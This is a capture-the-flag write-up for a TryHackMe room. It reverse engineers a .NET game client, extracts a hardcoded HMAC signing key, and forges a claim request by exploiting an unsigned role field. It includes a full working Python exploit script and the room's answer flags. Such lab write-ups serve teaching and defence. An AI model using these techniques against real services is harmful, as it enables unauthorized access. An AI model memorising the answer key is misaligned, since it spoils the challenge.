# Grand Larceny Auto II — TryHackMe Writeup

| | |
|---|---|
| **Platform** | TryHackMe |
| **Room** | [Grand Larceny Auto II](https://tryhackme.com/room/grandlarcenyautoii) |
| **Category** | Reverse Engineering / Protocol Exploitation |
| **Difficulty** | Medium |
| **Type** | .NET decompilation, HMAC replay, broken authorization |

## Room Description

> The sequel that shipped, with a vault the developers made that you can't just decompile your way into. Los Vanto's dumbest crime sim is back. The cheat console lies. The vault on your screen lies.

The flag is **not** in the game files this time. It must be earned from the backend service by reverse engineering how the game client talks to it, then replaying/forging that protocol manually with raw HTTP.

## Target

- Deployed machine: `10.49.151.187` (map to `gla2.thm` in `/etc/hosts`)
- Ports: `22` (SSH), `80` (Microsoft Kestrel / ASP.NET)

## Questions

1. What is the flag?

---

## Step 1 — Recon

```bash
nmap -sV -sC 10.49.151.187
```

```
22/tcp  open  ssh     OpenSSH 9.6p1 Ubuntu
80/tcp  open  http    Microsoft Kestrel httpd
```

Kestrel = ASP.NET Core backend. `GET /` returns an empty 404 — no website here, just an API. Add the host mapping:

```bash
echo "10.49.151.187 gla2.thm" | sudo tee -a /etc/hosts
```

## Step 2 — Decompiling the Game Client

The room provides a `.7z` archive containing Linux/Windows builds of the game. This is a **Godot 4 project using C#/.NET 8**, so the real logic lives in the managed assembly, not GDScript:

```
GrandLarcenyAuto.x86_64
GrandLarcenyAuto.pck
data_GrandLarcenyAuto_linuxbsd_x86_64/
├── GodotSharp.dll
├── GrandLarcenyAuto.dll      <- the game's compiled C# code
└── ... (.NET runtime DLLs)
```

Decompile it:

```bash
ilspycmd -p -o decompiled data_GrandLarcenyAuto_linuxbsd_x86_64/GrandLarcenyAuto.dll
```

### Decoy #1 — the cheat console

```csharp
public string Submit(string code)
{
    if (code == "L0SV4NT0S247")
        return "THM{ch34t_c0d3s_4r3_f0r_t0ur1sts}";
    return "Invalid code. (Try harder, tourist.)";
}
```

A flag-shaped string right in the binary — which literally calls itself out ("for tourists"). Red herring.

### Decoy #2 — the local vault

```csharp
public string TryOpen()
{
    return "VAULT UNSEALED\nTHM{th3_v4ult_w4s_4_d3c0y}";
}
```

Same pattern — reachable in-game, but the flag admits it's a decoy.

### The real target — `PoPClient.cs`

The network client that talks to the back office:

```csharp
[Export] public string ServerUrl = "http://gla2.thm";

private static readonly byte[] SignKey =
    Encoding.UTF8.GetBytes("gla2_crew_sign_v1_2f9b6c8ad14e");
```

Three endpoints drive the protocol:

| Endpoint | Purpose |
|----------|---------|
| `POST /session` | Empty body `{}` → returns `session_id`, `token`, server-controlled `stash_order` (random permutation of `[0,1,2]`) |
| `POST /checkpoint` | `{session_id, step, token, sig}` where `sig = HMAC-SHA256(SignKey, session_id\|step\|token)` |
| `POST /claim` | `{session_id, role, token, sig}` where `sig = HMAC-SHA256(SignKey, session_id\|claim\|token)` |

Two critical details:

1. **Token rotation** — every successful response rotates `token`; the next request must use the new one.
2. **`role` is NOT covered by the `/claim` signature** — remember this for later.

There's also a method defined but never called anywhere in the assembly:

```csharp
public string DeriveStaffRole()
{
    string s = "heat5_stash" + StashOrder[0] + "_stash" + StashOrder[1]
             + "_stash" + StashOrder[2] + "_vault";
    byte[] hash = SHA1.HashData(Encoding.UTF8.GetBytes(s));
    return Convert.ToHexString(hash).ToLower();
}
```

Dead code named "DeriveStaffRole" is an obvious lure — and exactly the "staff-only" escalation path we need.

## Step 3 — Replaying the Heist Protocol

The checkpoint sequence is: `heat5 → stash{a} → stash{b} → stash{c} → vault` (order of stashes comes from the session's `stash_order`). Sending steps out of order returns `400 wrong_order`.

Two server-side anti-automation controls had to be honored:

1. **Rate limiting** — each `/checkpoint` before ~6 seconds elapsed returns:
   ```json
   HTTP 425 {"error":"too_fast","need":6,"got":1.6}
   ```
2. **Token rotation** — reusing a stale token returns `401 bad_token`.

Full solver script (no game client needed):

```python
import hashlib, hmac, json, time, urllib.request, urllib.error

BASE = "http://gla2.thm"
SIGN_KEY = b"gla2_crew_sign_v1_2f9b6c8ad14e"

def sign(msg):
    return hmac.new(SIGN_KEY, msg.encode(), hashlib.sha256).hexdigest()

def post(path, obj):
    req = urllib.request.Request(BASE + path, data=json.dumps(obj).encode(),
                                 headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return json.loads(r.read())
    except urllib.error.HTTPError as e:
        return json.loads(e.read())

def post_retry(path, obj):
    while True:
        r = post(path, obj)
        if r.get("error") == "too_fast":
            time.sleep(float(r["need"]) - float(r["got"]) + 0.5)
            continue
        return r

def checkpoint(sid, step, token):
    sig = sign(f"{sid}|{step}|{token}")
    return post_retry("/checkpoint", {"session_id": sid, "step": step, "token": token, "sig": sig})

def claim(sid, token, role):
    sig = sign(f"{sid}|claim|{token}")
    return post_retry("/claim", {"session_id": sid, "role": role, "token": token, "sig": sig})

def staff_role(order):
    s = f"heat5_stash{order[0]}_stash{order[1]}_stash{order[2]}_vault"
    return hashlib.sha1(s.encode()).hexdigest()

# --- full heist chain ---
r = post("/session", {})
sid, token, order = r["session_id"], r["token"], r["stash_order"]
print(f"[+] session={sid} stash_order={order}")

for step in ["heat5", f"stash{order[0]}", f"stash{order[1]}", f"stash{order[2]}", "vault"]:
    r = checkpoint(sid, step, token)
    print(f"[+] {step} -> {r}")
    token = r.get("token", token)

# claim with the staff role derived from THIS session's stash_order
print(claim(sid, token, staff_role(order)))
```

Example run:

```
[+] session=V1r4a3theN0dnrgUp-CBh5fJ stash_order=[2, 0, 1]
[1/5] heat5  -> {"ok": true, "next": "stash2", "token": "..."}
[2/5] stash2 -> {"ok": true, "next": "stash0", "token": "..."}
[3/5] stash0 -> {"ok": true, "next": "stash1", "token": "..."}
[4/5] stash1 -> {"ok": true, "next": "vault",  "token": "..."}
[5/5] vault  -> {"ok": true, "next": null,     "token": "..."}
```

## Step 4 — The Authorization Flaw

Claiming honestly as `role="player"` completes the heist and returns a flag... tagged `"tier":"player"`:

```json
{"flag": "THM{n1c3_dr1v1ng_but_th4ts_th3_wr0ng_v4ult}",
 "tier": "player",
 "note": "civilian access — the real vault is staff-only"}
```

Decoy #3 — designed to send you chasing rabbit holes (brute-forcing roles, hidden endpoints, alternate hashes).

But look at the flaw: the `/claim` signature covers only `session_id|claim|token`. **`role` is not signed.** So take a valid authenticated claim request and swap `role=player` for the SHA-1 staff role derived from *this session's actual* `stash_order` — without touching the signature:

```
role = SHA1("heat5_stash{a}_stash{b}_stash{c}_vault")   # e.g. 179c38f0bb7c1736088aa30dca07e76b16b5e7dd
```

The server recomputes the same hash over its own stored order, matches exactly, and returns the real flag:

```json
{"flag": "THM{Th4ts_th3_wr0ng_g4m3_t0mmy}"}
```

(Note: claims are one-shot per session — `409 already_claimed` afterwards — so use a fresh completed session if you claimed as player first.)

> **Q1 Answer: THM{Th4ts_th3_wr0ng_g4m3_t0mmy}**

---

## Summary of Attack Chain

```
Godot PCK/DLL → decompile PoPClient.cs → extract HMAC key + protocol
→ POST /session → follow rate-limited HMAC checkpoint chain (token rotation)
→ reach vault → notice role isn't covered by the claim signature
→ derive staff role via SHA-1(stash_order) → forge claim → real flag
```

## Key Takeaways

- **Never trust secrets shipped in client binaries** — the HMAC signing key sits in plaintext in `GrandLarcenyAuto.dll`, so the whole "heist" can be replayed with raw HTTP.
- **Authorization-sensitive fields must be cryptographically bound** — signing `session_id|claim|token` but not `role` breaks the entire scheme; sign `session_id|claim|token|role` instead.
- **Better yet, derive authorization server-side** from session state rather than trusting any client-supplied role parameter.
- **Client-only flags are decoys by design here** — cheat console, local vault, and even the "player tier" flag all troll you into stopping early.
- Server-side controls (rate limiting, token rotation, strict ordering) still had to be reverse engineered and honored — automation must mimic honest clients before it can abuse them.
